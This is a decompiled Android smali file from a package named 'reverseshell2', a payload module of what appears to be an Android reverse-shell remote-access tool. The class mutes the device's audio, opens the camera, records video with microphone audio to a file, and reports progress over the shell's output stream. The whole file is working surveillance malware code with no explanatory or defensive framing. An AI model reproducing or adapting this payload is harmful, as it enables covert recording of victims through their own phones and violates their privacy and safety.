.class Lcom/example/reverseshell2/Payloads/videoRecorder$1;
.super Ljava/lang/Object;
.source "videoRecorder.java"

# interfaces
.implements Landroid/view/SurfaceHolder$Callback;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/example/reverseshell2/Payloads/videoRecorder;->startVideo(ILjava/io/OutputStream;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

.field final synthetic val$cameraID:I

.field final synthetic val$outputStream:Ljava/io/OutputStream;


# direct methods
.method constructor <init>(Lcom/example/reverseshell2/Payloads/videoRecorder;ILjava/io/OutputStream;)V
    .locals 0
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 106
    iput-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iput p2, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$cameraID:I

    iput-object p3, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$outputStream:Ljava/io/OutputStream;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public surfaceChanged(Landroid/view/SurfaceHolder;III)V
    .locals 0

    return-void
.end method

.method public surfaceCreated(Landroid/view/SurfaceHolder;)V
    .locals 4

    .line 109
    const-string v0, "Failed to open camera\n"

    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {v1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$mmuteAudio(Lcom/example/reverseshell2/Payloads/videoRecorder;)V

    .line 111
    :try_start_0
    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iget v2, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$cameraID:I

    invoke-static {v2}, Landroid/hardware/Camera;->open(I)Landroid/hardware/Camera;

    move-result-object v2

    invoke-static {v1, v2}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fputcamera(Lcom/example/reverseshell2/Payloads/videoRecorder;Landroid/hardware/Camera;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_1

    .line 118
    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {v1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetcamera(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/hardware/Camera;

    move-result-object v1

    if-nez v1, :cond_0

    .line 119
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$outputStream:Ljava/io/OutputStream;

    invoke-static {p1, v1, v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$mwriteAsync(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V

    return-void

    .line 124
    :cond_0
    :try_start_1
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    new-instance v1, Landroid/media/MediaRecorder;

    invoke-direct {v1}, Landroid/media/MediaRecorder;-><init>()V

    invoke-static {v0, v1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fputmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;Landroid/media/MediaRecorder;)V

    .line 125
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetcamera(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/hardware/Camera;

    move-result-object v0

    invoke-virtual {v0}, Landroid/hardware/Camera;->unlock()V

    .line 126
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object v0

    invoke-interface {p1}, Landroid/view/SurfaceHolder;->getSurface()Landroid/view/Surface;

    move-result-object p1

    invoke-virtual {v0, p1}, Landroid/media/MediaRecorder;->setPreviewDisplay(Landroid/view/Surface;)V

    .line 127
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetcamera(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/hardware/Camera;

    move-result-object v0

    invoke-virtual {p1, v0}, Landroid/media/MediaRecorder;->setCamera(Landroid/hardware/Camera;)V

    .line 128
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    const/4 v0, 0x5

    invoke-virtual {p1, v0}, Landroid/media/MediaRecorder;->setAudioSource(I)V

    .line 129
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    const/4 v0, 0x1

    invoke-virtual {p1, v0}, Landroid/media/MediaRecorder;->setVideoSource(I)V

    .line 130
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    iget v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$cameraID:I

    const/4 v1, 0x4

    invoke-static {v0, v1}, Landroid/media/CamcorderProfile;->get(II)Landroid/media/CamcorderProfile;

    move-result-object v0

    invoke-virtual {p1, v0}, Landroid/media/MediaRecorder;->setProfile(Landroid/media/CamcorderProfile;)V

    .line 131
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iget-object v0, v0, Lcom/example/reverseshell2/Payloads/videoRecorder;->videoFile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Landroid/media/MediaRecorder;->setOutputFile(Ljava/lang/String;)V

    .line 132
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    invoke-virtual {p1}, Landroid/media/MediaRecorder;->prepare()V

    .line 133
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$fgetmediaRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)Landroid/media/MediaRecorder;

    move-result-object p1

    invoke-virtual {p1}, Landroid/media/MediaRecorder;->start()V

    .line 134
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$outputStream:Ljava/io/OutputStream;

    const-string v1, "Started Recording Video\n"

    invoke-static {p1, v0, v1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$mwriteAsync(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    return-void

    :catch_0
    move-exception p1

    .line 136
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 137
    iget-object v0, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$outputStream:Ljava/io/OutputStream;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "Error in Initializing Camera: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n"

    invoke-virtual {v2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {v0, v1, p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$mwriteAsync(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V

    .line 138
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    invoke-static {p1}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$mreleaseRecorder(Lcom/example/reverseshell2/Payloads/videoRecorder;)V

    return-void

    :catch_1
    move-exception p1

    .line 113
    sget-object v1, Lcom/example/reverseshell2/Payloads/videoRecorder;->TAG:Ljava/lang/String;

    const-string v2, "Error in opening camera"

    invoke-static {v1, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 114
    invoke-virtual {p1}, Ljava/lang/Exception;->printStackTrace()V

    .line 115
    iget-object p1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->this$0:Lcom/example/reverseshell2/Payloads/videoRecorder;

    iget-object v1, p0, Lcom/example/reverseshell2/Payloads/videoRecorder$1;->val$outputStream:Ljava/io/OutputStream;

    invoke-static {p1, v1, v0}, Lcom/example/reverseshell2/Payloads/videoRecorder;->-$$Nest$mwriteAsync(Lcom/example/reverseshell2/Payloads/videoRecorder;Ljava/io/OutputStream;Ljava/lang/String;)V

    return-void
.end method

.method public surfaceDestroyed(Landroid/view/SurfaceHolder;)V
    .locals 0

    return-void
.end method
